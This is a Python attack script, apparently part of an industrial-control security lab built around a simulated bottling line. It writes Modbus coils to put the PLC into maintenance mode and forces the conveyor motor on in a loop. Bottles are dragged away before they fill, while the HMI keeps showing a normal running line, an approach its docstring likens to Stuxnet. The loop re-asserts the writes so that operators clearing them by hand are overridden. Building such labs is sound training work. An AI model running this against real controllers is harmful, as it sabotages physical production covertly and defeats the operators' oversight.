#!/usr/bin/env python
"""New attack, no original counterpart — the force I/O-style counterpart
to force_maintenance_overflow.py, but for product QUALITY instead of
quantity. Where that one forces too much water in, this drags every
bottle away from the nozzle before it can fill at all.

Real-world precedent: this actually mirrors Stuxnet's effect more
closely than the overflow attack does. Stuxnet didn't just flip an
actuator — it manipulated Natanz's centrifuge rotor speed to degrade
the FINAL GRADE of the uranium produced, while replaying 21 seconds of
recorded normal sensor values back to operators so nothing looked wrong
("To Kill a Centrifuge", cyber-peace.org; see also the mbaps/§6.4
Stuxnet references already in ARCHITECTURE.md). This script reproduces
that same shape at this plant's scale: force a process parameter so the
PRODUCT comes out degraded (near-empty bottles instead of full ones),
while the line keeps running and RUN/MOTOR look completely ordinary to
anyone glancing at the HMI.

Mechanism: softPlc.js's state machine holds MOTOR=false while a bottle
is at the station being filled (the FILLING state, ARCHITECTURE.md §6)
— that's what keeps a bottle still long enough to actually fill. This
engages MOTOR_MAINTENANCE (ARCHITECTURE.md §6.4) and continuously
forces MOTOR=1 regardless of what the state machine wants, so a bottle
never gets to sit still: the station's sensor window is exactly one
conveyor step wide (worldSim.js), so a bottle is dragged out of it
after exactly one scan (~100ms) of filling — one FILL_RATE increment,
nowhere near BOTTLE_CAPACITY — before the next bottle takes its place
and suffers the same fate.

Deliberately does NOT touch RUN — start the line from the HMI first,
same as any other attack here. RUN and the HMI's "Running" state stay
completely unremarkable the whole time this runs; only the product
itself is affected.
"""

import argparse
import time

from common import (
    LEVEL,
    MOTOR,
    MOTOR_MAINTENANCE,
    UNIT_ID,
    connect,
    run_until_interrupted,
)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=502)
    parser.add_argument(
        "--verify",
        action="store_true",
        help="count CONTACT pulses (bottles reaching the station) vs. whether LEVEL ever trips (a bottle actually finishing a fill), reported once per second",
    )
    args = parser.parse_args()

    client = connect(args.host, args.port)

    print(f"Engaging MOTOR_MAINTENANCE, then forcing MOTOR=1 on {args.host}:{args.port} (Ctrl+C to stop)...")
    print("Start the line from the HMI if it isn't already running — RUN is left untouched by this script.")

    contact_pulses = 0
    level_trips = 0
    last_contact = False
    last_level = False
    last_report = time.monotonic()

    def step():
        nonlocal contact_pulses, level_trips, last_contact, last_level, last_report

        # Re-assert every iteration, not just once: a defender clearing
        # MOTOR_MAINTENANCE (or MOTOR itself) by hand should have to
        # fight this loop, the same way the other maintenance-mode
        # attack and deny_stop.py's flood do, rather than this silently
        # ending after one write pair.
        client.write_coil(MOTOR_MAINTENANCE, True, slave=UNIT_ID)
        client.write_coil(MOTOR, True, slave=UNIT_ID)

        if not args.verify:
            return

        # LEVEL and CONTACT are adjacent Discrete Inputs (common.py) —
        # one read covers both.
        rr = client.read_discrete_inputs(LEVEL, count=2, slave=UNIT_ID)
        if rr.isError():
            return
        level, contact = rr.bits[0], rr.bits[1]
        if contact and not last_contact:
            contact_pulses += 1
        if level and not last_level:
            level_trips += 1
        last_contact, last_level = contact, level

        now = time.monotonic()
        if now - last_report >= 1.0:
            print(
                f"  {contact_pulses} bottle(s) have reached the station, "
                f"{level_trips} ever finished filling (LEVEL tripped) — "
                "the gap is bottles shipping underfilled"
            )
            last_report = now

    run_until_interrupted(client, step)


if __name__ == "__main__":
    main()
